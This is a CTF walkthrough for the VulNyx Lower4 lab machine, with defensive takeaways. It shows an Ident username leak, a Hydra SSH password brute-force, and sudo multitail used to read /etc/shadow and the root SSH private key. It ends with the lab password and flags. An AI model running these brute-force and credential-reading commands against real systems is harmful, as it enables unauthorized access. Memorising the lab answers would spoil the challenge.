+++
title = "Lower4 - Walkthrough"
date = "2026-11-02"
author = "nvru"
description = "Walkthrough for the VulNyx Lower4 machine."
tags = [
  "ctf",
  "walkthrough",
  "vulnyx",
  "linux",
  "apache",
  "ssh",
  "ident",
  "hydra",
  "multitail",
  "sudo",
  "privilege-escalation",
  "easy"
]
draft = false
+++

## Overview

- **Platform**: `Vulnyx`
- **Difficulty**: `Low`
- **OS**: `Linux`
- **Attacker IP:** `10.10.10.2`
- **Target Machine IP:** `10.10.10.7`

The objective was to enumerate the target, discover a valid username through the Ident service, obtain SSH access by recovering the user's password, and escalate privileges by abusing an unrestricted sudo permission on `multitail`.

---

## Port Scanning

### RustScan

```bash
rustscan -a 10.10.10.7 -b 500 -- -sC -sV -A -oN nmap/init
```

### Results

```text
PORT    STATE SERVICE REASON  VERSION
22/tcp  open  ssh     syn-ack OpenSSH 8.4p1 Debian 5+deb11u1
80/tcp  open  http    syn-ack Apache httpd 2.4.56 (Debian)
113/tcp open  ident?  syn-ack
```

Three services were exposed:

- SSH on port 22
- HTTP (Apache) on port 80
- Ident on port 113

The Ident service was particularly interesting because the Nmap output revealed a possible username: `lucifer`.

I decided to investigate this further.

---

## Enumeration

### HTTP Enumeration

I started by visiting the website:

```text
http://10.10.10.7
```

The website displayed the default Debian Apache landing page.

![Default Apache landing page](/images/vulnyx/lower4/http.png)

I also checked for a `robots.txt` file, but nothing useful was found.

Next, I ran Nikto to look for common web server misconfigurations and vulnerabilities.

```bash
nikto -h http://10.10.10.7
```

Unfortunately, nothing interesting was discovered through HTTP enumeration.

Since the Ident service had revealed a potential username, I moved on to investigating it.

### Ident Enumeration

During the initial Nmap scan, the Ident service revealed the username:

```text
lucifer
```

This gave me a potential username to test against the SSH service.

### SSH Password Discovery

With a valid username identified, I attempted to recover its password using Hydra and the RockYou wordlist.

```bash
hydra -l lucifer -P /usr/share/seclist/Passwords/Leaked-Databases/rockyou.txt ssh://10.10.10.7
```

The attempt successfully recovered the SSH credentials for `lucifer`.

![Pwn Lucifer](/images/vulnyx/lower4/pwn_lucifer.png)

---

## Initial Access

### SSH Login

After obtaining the credentials, I connected to the target through SSH.

```bash
ssh lucifer@10.10.10.7
```

The login was successful, giving me an interactive shell as `lucifer`.

![Successful SSH login as lucifer](/images/vulnyx/lower4/ssh_luci.png)

---

## Privilege Escalation

### Checking Sudo Permissions

After obtaining access, I started by checking the user's sudo permissions.

```bash
sudo -l
```

The output revealed an interesting permission: `lucifer` could execute `/usr/bin/multitail` as root without providing a password.

![Sudo permissions for lucifer](/images/vulnyx/lower4/sudo_luci.png)

This immediately caught my attention because `multitail` is a utility used to monitor and display multiple log files in a terminal.

### Enumerating Multitail

I checked the available options and help menu to understand how the program could be used.

One interesting option was `-i`, which allows the program to read a specified file.

For example, I could use it to view `/etc/shadow` with root privileges:

```bash
sudo /usr/bin/multitail -i /etc/shadow
```

![Viewing /etc/shadow through multitail](/images/vulnyx/lower4/shadow.png)

This confirmed that the unrestricted sudo permission allowed access to files that were normally restricted to the root user.

### Reading the Root SSH Private Key

Instead of attempting to crack the root password hash, I decided to check whether the root SSH private key could also be accessed through `multitail`.

I used the following command:

```bash
sudo /usr/bin/multitail -i /root/.ssh/id_rsa
```

The command displayed the contents of the root SSH private key.

![Reading the root SSH private key](/images/vulnyx/lower4/ssh_key_ssh.png)

Since I now had access to the private key, I could use it to authenticate as root through SSH.

### Root Access

I saved the recovered private key locally and used it to connect to the target as root.

After fixing the key permissions, I connected using:

```bash
chmod 600 id_rsa

ssh -i id_rsa root@10.10.10.7
```

The authentication was successful, providing full root access to the machine.

![Root access obtained](/images/vulnyx/lower4/root.png)

---

## Privilege Escalation Summary

The privilege escalation path was straightforward:

1. Enumerate the exposed SSH, HTTP, and Ident services.
2. Discover the `lucifer` username through Ident enumeration.
3. Recover the user's SSH password using Hydra.
4. Gain initial access through SSH.
5. Enumerate sudo permissions using `sudo -l`.
6. Discover that `lucifer` could execute `multitail` as root without a password.
7. Abuse the unrestricted file-reading functionality to access `/root/.ssh/id_rsa`.
8. Use the recovered private key to authenticate as root.

The main vulnerability was an overly permissive sudo rule that allowed an unprivileged user to execute `multitail` as root and access sensitive files.

---

## Key Takeaways

- Ident services can disclose useful information about local usernames.
- Always investigate usernames discovered during service enumeration.
- Check sudo permissions immediately after obtaining initial access.
- Utilities that can read arbitrary files may introduce serious security risks when allowed through unrestricted sudo rules.
- Never allow unprivileged users to execute file-reading utilities as root without appropriate restrictions.

This machine was a good example of how information disclosure combined with an overly permissive sudo configuration can lead to complete system compromise.

## Credentials

```text
User: lucifer
Password: 78945123

Root access: Obtained through the recovered root SSH private key.
```

## Flags

```text
user:8e99e9f5a7d2d7a067314e34d9fd957f
root:c07db370f9e16dcde97d554b38c9c08e
```
